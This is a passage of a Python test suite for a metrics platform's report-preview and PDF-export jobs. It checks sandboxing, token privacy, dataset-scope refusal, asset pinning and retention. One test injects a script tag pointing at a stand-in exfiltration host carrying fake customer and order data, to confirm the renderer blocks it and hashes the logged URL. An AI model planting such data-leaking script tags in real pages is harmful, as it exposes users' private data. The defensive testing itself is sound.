import base64
import hashlib
import json
import re
from html.parser import HTMLParser
from pathlib import Path

ROOT = Path(__file__).resolve().parents[4]


class Pins(HTMLParser):
    def __init__(self) -> None:
        super().__init__()
        self.pins: set[tuple[str, str]] = set()

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        values = dict(attrs)
        url = values.get("src") if tag == "script" else values.get("href")
        if url and url.startswith("https://"):
            self.pins.add((url, str(values.get("integrity"))))


def test_preview_lock_matches_every_report_integrity() -> None:
    locked = json.loads((ROOT / "stack/runner/preview_assets.lock.json").read_text())
    report_pins = set()
    for path in (ROOT / "stack/testkit/fixtures/reports/ecommerce").rglob("*.html"):
        parser = Pins()
        parser.feed(path.read_text())
        report_pins.update(parser.pins)
    assert report_pins
    assert report_pins == {
        (asset["url"], "sha384-" + asset["sha384"])
        for asset in locked
        if asset["content_type"] != "font/woff2"
    }
    for asset in locked:
        assert len(bytes.fromhex(asset["sha256"])) == hashlib.sha256().digest_size
        assert len(base64.b64decode(asset["sha384"])) == hashlib.sha384().digest_size


def test_png_must_decode_completely() -> None:
    import io

    import pytest
    from PIL import Image

    from metrics_book_runner.jobs.report_previews import decoded_png

    for data in (b"\x89PNG\r\n\x1a\n", b"not a png"):
        with pytest.raises((ValueError, OSError)):
            decoded_png(data)
    buffer = io.BytesIO()
    Image.new("RGB", (1280, 800), "white").save(buffer, format="PNG")
    decoded_png(buffer.getvalue())
    with pytest.raises((ValueError, OSError)):
        decoded_png(buffer.getvalue() + b"trailing report data")
    with pytest.raises((ValueError, OSError)):
        decoded_png(buffer.getvalue()[:100])


def test_browser_blocks_other_origins_and_api_paths_and_keeps_the_token_private(
    preview_stack: dict[str, object],
    trap,
) -> None:
    import json

    import pytest
    from playwright.sync_api import Error, sync_playwright

    from metrics_book_runner.jobs.report_previews import BrowserRequests, token_for

    origin = str(preview_stack["origin"])
    token = token_for(origin, origin, preview_stack["key"], "viewer")
    with sync_playwright() as playwright:
        browser = playwright.chromium.launch()
        try:
            context = browser.new_context(service_workers="block")
            requests = BrowserRequests(
                origin,
                token,
                ROOT / ".metrics_book/state/preview-assets",
                ("ecommerce_site",),
            )
            context.route("**/*", requests.handle)
            page = context.new_page()
            logs = []
            page.on("console", lambda message: logs.append(message.text))
            page.goto(
                origin + "/report-preview?path=fixtures/ecommerce/site/funnel.html"
                "&theme=light"
            )
            page.frame_locator("iframe").locator(
                "body[data-report-settled=passed]"
            ).wait_for(timeout=90000, state="attached")
            import io

            from PIL import Image

            chart = page.frames[-1].locator("canvas").first
            assert chart.count() == 1
            with Image.open(io.BytesIO(chart.screenshot())) as image:
                assert any(
                    low != high for low, high in image.convert("RGB").getextrema()
                )
            assert (
                page.frames[-1].evaluate(
                    "new Intl.NumberFormat(undefined, "
                    '{style:"currency",currency:"EUR"}).format("1000")'
                )
                == "1.000,00\u00a0€"
            )
            assert re.search(
                r"\d+,\d{2}\s€", page.frames[-1].locator("body").inner_text()
            )
            assert requests.queried_datasets == {"ecommerce_site"}
            assert requests.result_ids
            assert page.evaluate(
                "url => fetch(url).then(() => false, () => true)",
                origin + "/api/v1/query%2Dresults/00000000-0000-0000-0000-000000000000",
            )
            assert requests.last_failure == "preview_dataset_undeclared"
            for url in (
                origin + "/api/v1/me",
                origin + "/api/v1/ops/runs",
                origin + "/health",
                origin + "/brand/brand.json",
            ):
                assert page.evaluate(
                    "url => fetch(url).then(() => false, () => true)", url
                )
            assert any("/api/v1/me" in url for url in requests.blocked)
            assert any("/api/v1/ops/runs" in url for url in requests.blocked)
            assert page.frames[-1].evaluate(
                """origin => Promise.all(['/api/v1/me', '/api/v1/ops/runs'].map(
                  path => fetch(origin + path).then(() => false, () => true)
                ))""",
                origin,
            ) == [True, True]
            assert all(token not in frame.content() for frame in page.frames)
            assert token not in json.dumps(
                page.evaluate(
                    "Object.entries(localStorage).concat(Object.entries(sessionStorage))"
                )
            )
            assert token not in "\n".join(logs)
            assert token not in json.dumps(context.cookies())
            assert all(token not in value for value in requests.blocked)
            outside = context.new_page()
            foreign = f"http://127.0.0.1:{trap.server_port}/report-preview"
            with pytest.raises(Error):
                outside.goto(foreign)
            assert foreign in requests.blocked
            assert trap.count == 0
            assert trap.saw_authorization is False
            assert (
                page.evaluate(
                    "document.querySelector('iframe').contentDocument.querySelector('iframe').getAttribute('sandbox')"
                )
                == "allow-scripts"
            )
            context.close()
        finally:
            browser.close()


def test_build_refuses_both_asset_checksum_mismatches(tmp_path: Path) -> None:
    import subprocess
    import sys

    locked = json.loads((ROOT / "stack/runner/preview_assets.lock.json").read_text())
    for field in ("sha256", "sha384"):
        entry = {**locked[0], field: "wrong"}
        lock = tmp_path / "lock.json"
        lock.write_text(json.dumps([entry]))
        run = subprocess.run(
            [
                sys.executable,
                str(ROOT / "stack/runner/fetch_preview_assets.py"),
                str(lock),
                str(tmp_path / "assets"),
            ],
            capture_output=True,
            text=True,
            check=False,
        )
        assert run.returncode == 1
        assert "Preview asset checksum mismatch" in run.stderr
        assert not (tmp_path / "assets" / entry["file"]).exists()


def test_job_keeps_failed_previews_and_prunes_only_after_success(
    preview_stack: dict[str, object],
    tmp_path: Path,
    monkeypatch,
    receiver,
    image_render_child,
) -> None:
    import io
    import shutil
    import sys
    from types import FrameType

    import httpx
    import psycopg
    from PIL import Image

    from metrics_book.project import load_project
    from metrics_book.remote.key_material import SigningKey
    from metrics_book_runner import records
    from metrics_book_runner.context import JobContext
    from metrics_book_runner.jobs.report_previews import run, token_for
    from metrics_book_runner.lock import take_build_lock

    origin = str(preview_stack["origin"])
    key = preview_stack["key"]
    assert isinstance(key, SigningKey)
    root = tmp_path / "project"
    # This retention proof keeps one report audience role in a report-only project.
    shutil.copytree(
        str(preview_stack["project"]),
        root,
        ignore=shutil.ignore_patterns(
            "target", "dbt_packages", ".metrics_book", "logs", "pages", "shell.yml"
        ),
    )
    path = "fixtures/ecommerce/site/funnel.html"
    for report_file in (root / "semantic/apps").rglob("*.html"):
        if report_file.relative_to(root / "semantic/apps").as_posix() != path:
            report_file.unlink()
    project = load_project(root)
    # The job runs here; each render runs in the jobs image, as production
    # renders on Linux.
    from metrics_book_runner.jobs import report_previews

    monkeypatch.setattr(report_previews, "render_child", image_render_child)
    monkeypatch.setenv(
        "REPORT_PREVIEW_API_URL", origin.replace("127.0.0.1", "localhost")
    )
    monkeypatch.setenv("PUBLIC_BASE_URL", origin)
    monkeypatch.setenv(
        "REPORT_PREVIEW_ASSETS_URI",
        (ROOT / ".metrics_book/state/preview-assets").as_uri(),
    )
    monkeypatch.setenv("REPORT_PREVIEW_PRIVATE_JWK", json.dumps(key.private_jwk))
    monkeypatch.setenv("GATUS_URL", receiver.url)
    monkeypatch.setenv("GATUS_TOKEN", "synthetic-preview-heartbeat")
    monkeypatch.delenv("VICTORIAMETRICS_URL", raising=False)
    token = token_for(origin, origin, key, "viewer")
    database_url = f"postgresql://jobs_rw:jobs_rw_test@127.0.0.1:{preview_stack['database_port']}/{preview_stack['database_name']}"
    with psycopg.connect(database_url, autocommit=True) as connection:
        assert take_build_lock(connection, 0)

        def context(sha: str | None = None) -> JobContext:
            selected_sha = str(preview_stack["git_sha"]) if sha is None else sha
            run_id = records.start_run(
                connection,
                job="chain",
                trigger="manual",
                git_sha=selected_sha,
            )
            return JobContext(
                connection=connection,
                run_id=run_id,
                project=project,
                git_sha=selected_sha,
                args={},
                secret_values=(json.dumps(key.private_jwk), token),
            )

        def token_exchanges() -> int:
            logs = Path(str(preview_stack["project"])).parent / "api.log"
            return sum(
                entry.get("method") == "POST" and entry.get("route") == "/api/auth/*"
                for line in logs.read_text().splitlines()
                if line.startswith("{")
                for entry in [json.loads(line)]
            )

        first = context()
        before_tokens = token_exchanges()
        run(first)
        assert token_exchanges() - before_tokens == 1
        steps = connection.execute(
            "select status, detail from run_step where run_id=%s order by id",
            (first.run_id,),
        ).fetchall()
        assert [row[0] for row in steps] == ["passed", "passed"], steps
        records.finish_run(
            connection, first.run_id, "passed", None, release_locks=False
        )
        previous = connection.execute(
            "select theme,png,sha256,run_id from report_preview "
            "where report_path=%s order by theme",
            (path,),
        ).fetchall()
        assert len(previous) == 2
        assert previous[0][1] != previous[1][1]
        for _theme, png, digest, run_id in previous:
            assert hashlib.sha256(png).hexdigest() == digest
            assert str(run_id) == first.run_id
            with Image.open(io.BytesIO(png)) as image:
                assert image.size == (1280, 800)
                assert any(
                    low != high for low, high in image.convert("RGB").getextrema()
                )
        worker_report = root / "semantic/apps" / path
        declared = worker_report.read_text()
        from metrics_book.report_catalog import report_catalog

        try:
            for html, datasets in (
                (
                    declared.replace('"ecommerce_site"', '"ecommerce_sales"'),
                    ["ecommerce_sales"],
                ),
                ("<html><body>Static report</body></html>", []),
            ):
                worker_report.write_text(html)
                assert report_catalog(root)[0]["datasets"] == datasets
                undeclared = context()
                run(undeclared)
                assert (
                    connection.execute(
                        "select status,detail->>'code' from run_step "
                        "where run_id=%s order by id",
                        (undeclared.run_id,),
                    ).fetchall()
                    == [("failed", "preview_dataset_undeclared")] * 2
                )
                assert (
                    connection.execute(
                        "select theme,png,sha256,run_id from report_preview "
                        "where report_path=%s order by theme",
                        (path,),
                    ).fetchall()
                    == previous
                )
        finally:
            worker_report.write_text(declared)
        response = httpx.get(
            origin + f"/api/v1/reports/{path}/preview?theme=light",
            headers={"authorization": "Bearer " + token},
        )
        assert response.status_code == 200
        assert response.headers["x-report-role"] == "viewer"
        wrong = context("unserved-sha")
        run(wrong)
        assert connection.execute(
            "select status from run_step where run_id=%s", (wrong.run_id,)
        ).fetchall() == [("failed",), ("failed",)]
        assert (
            connection.execute(
                "select theme,png,sha256,run_id from report_preview "
                "where report_path=%s order by theme",
                (path,),
            ).fetchall()
            == previous
        )
        fixture_report = Path(str(preview_stack["project"])) / "semantic/apps" / path
        definition = fixture_report.read_text()
        unknown = "https://cdn.jsdelivr.net/npm/not-pinned@1.0.0/asset.js"
        try:
            fixture_report.write_text(
                definition.replace(
                    "</head>", f'<script src="{unknown}"></script></head>'
                )
            )
            second = context()
            run(second)
        finally:
            fixture_report.write_text(definition)
        failed = connection.execute(
            "select status, detail from run_step where run_id=%s order by id",
            (second.run_id,),
        ).fetchall()
        assert [row[0] for row in failed] == ["failed", "failed"]
        expected_url = (
            "https://cdn.jsdelivr.net/sha256:"
            + hashlib.sha256(b"/npm/not-pinned@1.0.0/asset.js").hexdigest()
        )
        assert all(row[1]["url"] == expected_url for row in failed)
        assert unknown not in json.dumps(failed)
        assert (
            connection.execute(
                "select theme,png,sha256,run_id from report_preview "
                "where report_path=%s order by theme",
                (path,),
            ).fetchall()
            == previous
        )
        assert any(
            "jobs_report-previews" in url and "success=false" in url
            for url, headers, body in receiver.received
        )
        assert token not in json.dumps(failed)
        hostile_url = "https://order-total-1234567-jane.exfil.test/private"
        try:
            fixture_report.write_text(
                definition.replace(
                    "</head>", f'<script src="{hostile_url}"></script></head>'
                )
            )
            hostile = context()
            run(hostile)
        finally:
            fixture_report.write_text(definition)
        hostile_steps = connection.execute(
            "select status,detail from run_step where run_id=%s order by id",
            (hostile.run_id,),
        ).fetchall()
        assert [row[0] for row in hostile_steps] == ["failed", "failed"]
        for _status, detail in hostile_steps:
            assert detail["code"] == "preview_request_blocked"
            assert (
                detail["url"]
                == "sha256:" + hashlib.sha256(hostile_url.encode()).hexdigest()
            )
            assert len(detail["url"]) <= 256
            assert "jane" not in json.dumps(detail) and "1234567" not in json.dumps(
                detail
            )
        connection.execute(
            "update run set status='failed' where id=%s", (first.run_id,)
        )
        assert (
            httpx.get(
                origin + f"/api/v1/reports/{path}/preview?theme=light",
                headers={"authorization": "Bearer " + token},
            ).status_code
            == 404
        )
        for old_path, role in (("gone.html", "viewer"), (path, "gone_role")):
            connection.execute(
                """insert into report_preview
                (report_path,role,theme,png,sha256,rendered_at,run_id)
                values (%s,%s,'light',%s,%s,now(),%s)""",
                (old_path, role, previous[0][1], previous[0][2], first.run_id),
            )
        third = context()
        run(third)
        assert connection.execute(
            "select report_path,role from report_preview order by theme"
        ).fetchall() == [(path, "viewer"), (path, "viewer")]
        from dataclasses import replace

        refreshed = context()
        before_tokens = token_exchanges()
        with monkeypatch.context() as patch:
            patch.setattr(report_previews, "TOKEN_REUSE_SECONDS", 0)
            run(refreshed)
        assert token_exchanges() - before_tokens == 2
        assert connection.execute(
            "select status from run_step where run_id=%s", (refreshed.run_id,)
        ).fetchall() == [("passed",), ("passed",)]
        bounded = context()
        readiness_budgets: list[float] = []

        def observe_readiness(frame: FrameType, event: str, _argument: object) -> None:
            if (
                event == "call"
                and frame.f_code is report_previews.confirm_api_sha.__code__
            ):
                readiness_budgets.append(frame.f_locals["wait_seconds"])

        previous_profile = sys.getprofile()
        try:
            sys.setprofile(observe_readiness)
            with monkeypatch.context() as patch:
                patch.setattr(report_previews, "TOTAL_TIMEOUT_SECONDS", 10)
                run(bounded)
        finally:
            sys.setprofile(previous_profile)
        assert readiness_budgets and all(
            0 <= value <= 10 for value in readiness_budgets
        )
        stable = connection.execute(
            "select report_path,role,theme,png,run_id from report_preview "
            "order by theme"
        ).fetchall()
        exhausted = context()
        with monkeypatch.context() as patch:
            patch.setattr(report_previews, "TOTAL_TIMEOUT_SECONDS", 0)
            run(exhausted)
        assert connection.execute(
            "select name,status,detail from run_step where run_id=%s",
            (exhausted.run_id,),
        ).fetchall() == [
            ("report_previews", "failed", {"code": "preview_budget_exhausted"})
        ]
        assert (
            connection.execute(
                "select report_path,role,theme,png,run_id from report_preview "
                "order by theme"
            ).fetchall()
            == stable
        )
        disabled = context()
        disabled.project = replace(
            project, stack=replace(project.stack, report_previews=False)
        )
        run(disabled)
        assert connection.execute(
            "select count(*) from run_step where run_id=%s", (disabled.run_id,)
        ).fetchone() == (0,)
        assert (
            connection.execute(
                "select report_path,role,theme,png,run_id from report_preview "
                "order by theme"
            ).fetchall()
            == stable
        )
        for report_file in (root / "semantic/apps").rglob("*.html"):
            report_file.unlink()
        run(context())
        assert connection.execute("select count(*) from report_preview").fetchone() == (
            0,
        )


def test_preview_bundle_has_no_person_screens(preview_stack: dict[str, object]) -> None:
    bundle = "\n".join(
        path.read_text()
        for path in (Path(str(preview_stack["spa_dir"])) / "preview/assets").glob(
            "*.js"
        )
    )
    assert bundle
    for route in ("/api/v1/me", "/admin/people", "/settings/connections"):
        assert route not in bundle


def test_empty_dataset_declaration_can_render_a_static_report(preview_stack) -> None:
    from metrics_book_runner.jobs.report_previews import decoded_png, render, token_for

    origin = str(preview_stack["origin"])
    path = "fixtures/ecommerce/site/funnel.html"
    fixture = Path(str(preview_stack["project"])) / "semantic/apps" / path
    original = fixture.read_text()
    try:
        fixture.write_text("<html><body>Static report</body></html>")
        png = render(
            origin,
            token_for(origin, origin, preview_stack["key"], "viewer"),
            path,
            "light",
            ROOT / ".metrics_book/state/preview-assets",
            (),
        )
        decoded_png(png)
    finally:
        fixture.write_text(original)


def test_blocked_diagnostics_do_not_store_report_data() -> None:
    from metrics_book_runner.jobs.report_previews import safe_url

    url = "https://example.invalid/row/customer@example.com?total=123.45#payload"
    measured = safe_url(url)
    assert measured == "sha256:" + hashlib.sha256(url.encode()).hexdigest()
    assert "customer" not in measured and "123.45" not in measured


def test_page_overview_preview_uses_the_same_isolated_renderer(
    preview_stack, image_render_child
) -> None:
    import io

    import pytest
    from PIL import Image

    from metrics_book_runner.jobs.report_previews import token_for

    origin = str(preview_stack["origin"])
    token = token_for(origin, origin, preview_stack["key"], "viewer")
    assets = ROOT / ".metrics_book/state/preview-assets"
    datasets = ("ecommerce_customers", "ecommerce_profit", "ecommerce_sales")
    rules = ("net_sales_down",)
    with pytest.raises(ValueError, match="preview_dataset_undeclared"):
        image_render_child(
            origin,
            token,
            "management/overview",
            "light",
            assets,
            kind="page",
            alert_rules=rules,
        )
    with pytest.raises(ValueError, match="preview_dataset_undeclared"):
        image_render_child(
            origin,
            token,
            "management/overview",
            "light",
            assets,
            kind="page",
            datasets=datasets,
            alert_rules=(),
        )
    images = []
    for theme in ("light", "dark"):
        png = image_render_child(
            origin,
            token,
            "management/overview",
            theme,
            assets,
            datasets=datasets,
            alert_rules=rules,
            kind="page",
        )
        output = ROOT / f".metrics_book/state/page-previews/overview-{theme}.png"
        output.parent.mkdir(parents=True, exist_ok=True)
        output.write_bytes(png)
        with Image.open(io.BytesIO(png)) as image:
            assert image.size == (1280, 800)
        images.append(png)
    assert images[0] != images[1]
    bundle = "\n".join(
        path.read_text()
        for path in (Path(str(preview_stack["spa_dir"])) / "page-preview/assets").glob(
            "*.js"
        )
    )
    for route in (
        "/api/v1/shell",
        "/api/v1/me",
        "/api/v1/apps",
        "/admin/people",
        "/settings/connections",
    ):
        assert re.search(r'["`]' + re.escape(route) + r'(?:["`/])', bundle) is None


def pdf_objects(pdf: bytes) -> int:
    """Parses a PDF's cross-reference table: every object it lists starts where
    the table says, every compressed stream inflates to its end, and the
    trailer names a root. Returns the number of pages."""
    import zlib

    end = re.search(rb"startxref\s+(\d+)\s+%%EOF\s*$", pdf)
    assert end is not None, pdf[-200:]
    start = int(end.group(1))
    table = re.match(rb"xref\s+0 (\d+)\s+", pdf[start:])
    assert table is not None, pdf[start : start + 80]
    count = int(table.group(1))
    body = start + table.end()
    entries = re.findall(rb"(\d{10}) (\d{5}) ([nf])", pdf[body : body + 20 * count])
    assert len(entries) == count
    trailer = pdf[body + 20 * count : end.start()].lstrip()
    assert trailer.startswith(b"trailer") and b"/Root" in trailer, trailer[:200]
    offsets = sorted(
        (int(offset), number)
        for number, (offset, _, kind) in enumerate(entries)
        if kind == b"n"
    )
    assert offsets
    for index, (offset, number) in enumerate(offsets):
        following = offsets[index + 1][0] if index + 1 < len(offsets) else start
        item = pdf[offset:following]
        assert re.match(rb"%d 0 obj\b" % number, item), item[:40]
        assert b"endobj" in item
        stream = re.search(rb"stream\r?\n", item)
        if stream is not None and b"/FlateDecode" in item[: stream.start()]:
            inflate = zlib.decompressobj()
            inflate.decompress(item[stream.end() :])
            assert inflate.eof, number
    return len(re.findall(rb"/Type\s*/Page\b", pdf))


def test_pdf_export_reads_its_page_through_the_planned_read_under_its_credential(
    preview_stack, monkeypatch, image_render_child
) -> None:
    """A PDF export, queued as `mb page export <path> --pdf` queues it and
    rendered by the export job in Chromium under the export's narrowed
    credential, reads its page through the planned page read: each planned
    query is decided and audited under the requester and linked to the read,
    no block queries on its own, and a planned query outside the export's
    datasets is refused and fails the export."""
    import time
    from types import SimpleNamespace

    import httpx
    import psycopg
    import pytest
    from psycopg.types.json import Jsonb

    from metrics_book_runner.jobs import page_exports
    from metrics_book_runner.jobs.report_previews import checked_pdf

    origin = str(preview_stack["origin"])
    page = "management/overview"
    database = (
        f"127.0.0.1:{preview_stack['database_port']}/{preview_stack['database_name']}"
    )
    api_log = Path(str(preview_stack["api_log"]))
    monkeypatch.setenv("REPORT_PREVIEW_API_URL", origin)
    monkeypatch.setenv(
        "REPORT_PREVIEW_ASSETS_URI",
        (ROOT / ".metrics_book/state/preview-assets").as_uri(),
    )
    outcomes: list[str] = []
    plans: list[dict[str, object]] = []
    reads: list[list[dict[str, object]]] = []
    probe = {"read": False}

    def render(
        api: str, token: str, path: str, theme: str, assets: Path, **options: object
    ) -> bytes:
        # The export's own plan, which runs nothing, and on request its read,
        # sent with its own bearer as the renderer's browser sends them.
        filters = options.get("filters")
        body = {"filters": filters} if filters else {}
        address = f"{api}/api/v1/pages/{path}/read"
        bearer = {"authorization": "Bearer " + token}
        with httpx.Client(trust_env=False, timeout=120) as client:
            plan = client.post(address, headers=bearer, json={**body, "plan": True})
            assert plan.status_code == 200, plan.text
            plans.append(plan.json())
            if probe["read"]:
                read = client.post(address, headers=bearer, json=body)
                assert read.status_code == 200, read.text
                reads.append([json.loads(line) for line in read.text.splitlines()])
        try:
            output = image_render_child(api, token, path, theme, assets, **options)
        except ValueError as error:
            outcomes.append(str(error))
            raise
        outcomes.append("rendered")
        return output

    monkeypatch.setattr(page_exports, "render_child", render)

    def run(export_id: str) -> list[dict[str, object]]:
        steps: list[dict[str, object]] = []
        with psycopg.connect(
            f"postgresql://jobs_rw:jobs_rw_test@{database}", autocommit=True
        ) as worker:
            page_exports.run(
                SimpleNamespace(
                    args={"export_id": export_id},
                    connection=worker,
                    git_sha=str(preview_stack["git_sha"]),
                    record_step=lambda *_, **fields: steps.append(fields),
                )
            )
        return steps

    def requests(offset: int, request_id: str) -> list[tuple[str, str, int, str]]:
        """The API's request log from offset, once it holds request_id."""
        deadline = time.monotonic() + 30
        while True:
            logged = [
                json.loads(line)
                for line in api_log.read_bytes()[offset:].decode().splitlines()
                if line.startswith("{")
            ]
            answered = [
                (entry["method"], entry["route"], entry["status"], entry["request_id"])
                for entry in logged
                if entry.get("msg") == "request"
            ]
            if any(entry[3] == request_id for entry in answered):
                return answered
            assert time.monotonic() < deadline, answered
            time.sleep(0.2)

    with (
        httpx.Client(
            base_url=origin, trust_env=False, timeout=60, headers={"origin": origin}
        ) as person,
        psycopg.connect(
            f"postgresql://migrator:migrator_test@{database}", autocommit=True
        ) as owner,
    ):
        # The person the preview stack bootstraps and signs in (check-ui-stack.ts).
        signed = person.post(
            "/api/auth/dev/sign-in", json={"email": "dev@metrics-book.test"}
        )
        assert signed.status_code == 200, signed.text

        def queue() -> tuple[str, int, int]:
            queued = person.post(
                f"/api/v1/pages/{page}/export", json={"format": "pdf", "filters": {}}
            )
            assert queued.status_code == 202, queued.text
            row = owner.execute(
                "select coalesce(max(id),0) from audit_event"
            ).fetchone()
            assert row is not None
            return (
                str(queued.json()["export_id"]),
                int(row[0]),
                len(api_log.read_bytes()),
            )

        def audit(after: int, requester: str) -> list[tuple[object, ...]]:
            return owner.execute(
                "select request_id::text,action,resource_id,status,dataset,metrics,"
                "principal_kind,via from audit_event "
                "where id>%s and principal_id=%s order by id",
                (after, requester),
            ).fetchall()

        # 1. The export job renders the page in Chromium under its credential.
        first, after, offset = queue()
        steps = run(first)
        assert outcomes == ["rendered"]
        assert steps[0]["status"] == "passed"
        exported = owner.execute(
            "select status,reason,file,requested_by,datasets "
            "from page_export where id=%s",
            (first,),
        ).fetchone()
        assert exported is not None
        status, reason, file, requester, datasets = exported
        assert (status, reason) == ("done", None)
        # 2. A valid PDF: the runner's own check, then its cross-references parse.
        pdf = bytes(file)
        checked_pdf(pdf)
        assert pdf_objects(pdf) >= 1
        # Every block drew: render_child returns only once the page's settled
        # marker says passed, and the runner fails a render on any part's error.
        (plan,) = plans
        assert plan["refused"] == [], plan
        assert len({query["dataset"] for query in plan["queries"]}) >= 2, plan
        rows = audit(after, requester)
        links = [row for row in rows if row[1] == "link_query"]
        (read,) = {row[0] for row in links}
        assert (read, "view", "page:" + page) in {row[:3] for row in rows}
        # The browser read the page through its read and sent no block's query.
        logged = requests(offset, read)
        assert ("POST", "/api/v1/pages/:path{.+}/read", 200, read) in logged
        assert [entry for entry in logged if entry[1] == "/api/v1/query"] == []
        # 3. Each planned query is decided, then answered, under the requester,
        # and linked to the read by link_query.
        linked = {str(row[2]) for row in links}
        assert len(linked) == len(links) == len(plan["queries"])
        queries = [row for row in rows if row[1] == "query"]
        for query in linked:
            assert [row[3] for row in queries if row[0] == query] == ["decided", "ok"]
        assert sorted(
            str(row[4]) for row in queries if row[0] in linked and row[3] == "ok"
        ) == sorted(str(query["dataset"]) for query in plan["queries"])
        assert {(row[6], row[7]) for row in links + queries} == {("person", "api")}
        # The other queries are the alerts block's current and comparison
        # values, which /api/v1/alerts reads for its declared rule.
        assert any(entry[1] == "/api/v1/alerts" for entry in logged)
        assert (
            sorted(
                (row[3], row[4], tuple(row[5] or ()))
                for row in queries
                if row[0] not in linked
            )
            == [("decided", "ecommerce_sales", ())] * 2
            + [("ok", "ecommerce_sales", ("total_net_sales_excl_vat",))] * 2
        )
        assert {str(row[4]) for row in queries} <= set(datasets)

        # 4. A planned query outside the export's datasets is refused.
        refused = sorted({str(query["dataset"]) for query in plan["queries"]})[0]
        second, after, offset = queue()
        scopes = owner.execute(
            "select required_filters from page_export where id=%s", (second,)
        ).fetchone()
        assert scopes is not None
        narrowed = [
            {
                **scope,
                "query_datasets": [
                    name for name in scope["query_datasets"] if name != refused
                ],
            }
            if "query_datasets" in scope
            else scope
            for scope in scopes[0]
        ]
        assert narrowed != scopes[0]
        owner.execute(
            "update page_export set required_filters=%s where id=%s",
            (Jsonb(narrowed), second),
        )
        probe["read"] = True
        with pytest.raises(ValueError, match=r"^page_export_failed$"):
            run(second)
        # A refused part fails the render with its own code.
        assert outcomes[1:] == ["preview_query_failed"]
        _, plan = plans
        assert refused not in {query["dataset"] for query in plan["queries"]}
        assert plan["refused"], plan
        (lines,) = reads
        assert lines[-1].get("done") is True, lines[-1]
        errors = [line for line in lines[:-1] if "error" in line]
        assert {(line["block"], line.get("part")) for line in errors} == {
            (part["block"], part.get("part")) for part in plan["refused"]
        }
        for line in errors:
            assert {
                key: line["error"].get(key) for key in ("status", "code", "field")
            } == {"status": 403, "code": "forbidden", "field": "dataset"}, line
        assert any("answer" in line for line in lines[:-1])
        assert [
            row
            for row in audit(after, requester)
            if row[1] == "query" and row[4] == refused
        ] == []
        assert owner.execute(
            "select count(*) from query_result where page_export_id=%s and dataset=%s",
            (second, refused),
        ).fetchone() == (0,)
        assert owner.execute(
            "select status,reason,file from page_export where id=%s", (second,)
        ).fetchone() == ("failed", "render_failed", None)


def test_page_job_keeps_failed_previews_and_prunes_only_after_success(
    preview_stack, tmp_path: Path, monkeypatch, image_render_child
) -> None:
    import shutil

    import psycopg
    import yaml
    from psycopg.rows import TupleRow

    from metrics_book.project import load_project, parse_yaml
    from metrics_book_runner import records
    from metrics_book_runner.context import JobContext
    from metrics_book_runner.jobs import report_previews
    from metrics_book_runner.lock import take_build_lock

    root = tmp_path / "project"
    shutil.copytree(
        str(preview_stack["project"]),
        root,
        ignore=shutil.ignore_patterns(
            "target", "dbt_packages", ".metrics_book", "logs"
        ),
    )
    path = "management/overview"
    page_file = root / "pages/management/overview.yml"
    document = parse_yaml(path, page_file.read_text())
    document["audience"] = ["viewer"]
    page_file.write_text(yaml.safe_dump(document))
    for candidate in (root / "pages").rglob("*.yml"):
        if candidate != page_file:
            candidate.unlink()
    for candidate in (root / "semantic/apps").rglob("*.html"):
        candidate.unlink()
    # The other pages are gone, and a script no page uses is refused.
    for candidate in (root / "blocks").glob("*.js"):
        if f"draw: {candidate.stem}" not in page_file.read_text():
            candidate.unlink()
    project = load_project(root)
    origin = str(preview_stack["origin"])
    key = preview_stack["key"]
    monkeypatch.setattr(report_previews, "render_child", image_render_child)
    monkeypatch.setenv("REPORT_PREVIEW_API_URL", origin)
    monkeypatch.setenv("PUBLIC_BASE_URL", origin)
    monkeypatch.setenv(
        "REPORT_PREVIEW_ASSETS_URI",
        (ROOT / ".metrics_book/state/preview-assets").as_uri(),
    )
    monkeypatch.setenv("REPORT_PREVIEW_PRIVATE_JWK", json.dumps(key.private_jwk))
    monkeypatch.delenv("GATUS_URL", raising=False)
    monkeypatch.delenv("VICTORIAMETRICS_URL", raising=False)
    database_url = f"postgresql://jobs_rw:jobs_rw_test@127.0.0.1:{preview_stack['database_port']}/{preview_stack['database_name']}"
    with psycopg.connect(database_url, autocommit=True) as connection:
        assert take_build_lock(connection, 0)

        def context() -> JobContext:
            sha = str(preview_stack["git_sha"])
            run_id = records.start_run(
                connection, job="chain", trigger="manual", git_sha=sha
            )
            return JobContext(
                connection=connection,
                run_id=run_id,
                project=project,
                git_sha=sha,
                args={},
                secret_values=(json.dumps(key.private_jwk),),
            )

        def rows() -> list[TupleRow]:
            return connection.execute(
                "select page_path,role,theme,png,sha256,run_id,catalog_datasets "
                "from page_preview order by page_path,role,theme"
            ).fetchall()

        first = context()
        report_previews.run(first)
        assert (
            connection.execute(
                "select name,status from run_step where run_id=%s order by id",
                (first.run_id,),
            ).fetchall()
            == [("page_preview", "passed")] * 2
        )
        records.finish_run(
            connection, first.run_id, "passed", None, release_locks=False
        )
        previous = rows()
        assert [(row[0], row[1], row[2]) for row in previous] == [
            (path, "viewer", "dark"),
            (path, "viewer", "light"),
        ]
        assert previous[0][3] != previous[1][3]
        assert all("ecommerce_sales" in row[6] for row in previous)
        assert all("scope:page-alerts-v1" in row[6] for row in previous)
        assert all(
            hashlib.sha256(row[3]).hexdigest() == row[4] and str(row[5]) == first.run_id
            for row in previous
        )
        for old_path, role in (("gone", "viewer"), (path, "gone_role")):
            connection.execute(
                "insert into page_preview(page_path,role,theme,png,sha256,"
                "rendered_at,run_id) "
                "values (%s,%s,'light',%s,%s,now(),%s)",
                (old_path, role, previous[0][3], previous[0][4], first.run_id),
            )
        before_failure = rows()
        assert len(before_failure) == 4
        # Catalog validation refuses the script left unused by the static replacement.
        scripts = {
            candidate: candidate.read_bytes()
            for candidate in (root / "blocks").glob("*.js")
        }
        for candidate in scripts:
            candidate.unlink()
        # An empty declared set must refuse queries from the API's live blocks.
        page_file.write_text(
            yaml.safe_dump(
                {
                    **document,
                    "sections": [
                        {"blocks": [{"prose": {"text": "Static declaration"}}]}
                    ],
                }
            )
        )
        failed = context()
        try:
            report_previews.run(failed)
        finally:
            page_file.write_text(yaml.safe_dump(document))
            for candidate, content in scripts.items():
                candidate.write_bytes(content)
        assert (
            connection.execute(
                "select name,status,detail->>'code' from run_step "
                "where run_id=%s order by id",
                (failed.run_id,),
            ).fetchall()
            == [("page_preview", "failed", "preview_dataset_undeclared")] * 2
        )
        assert rows() == before_failure
        records.finish_run(
            connection, failed.run_id, "failed", None, release_locks=False
        )
        passed = context()
        report_previews.run(passed)
        assert (
            connection.execute(
                "select name,status from run_step where run_id=%s order by id",
                (passed.run_id,),
            ).fetchall()
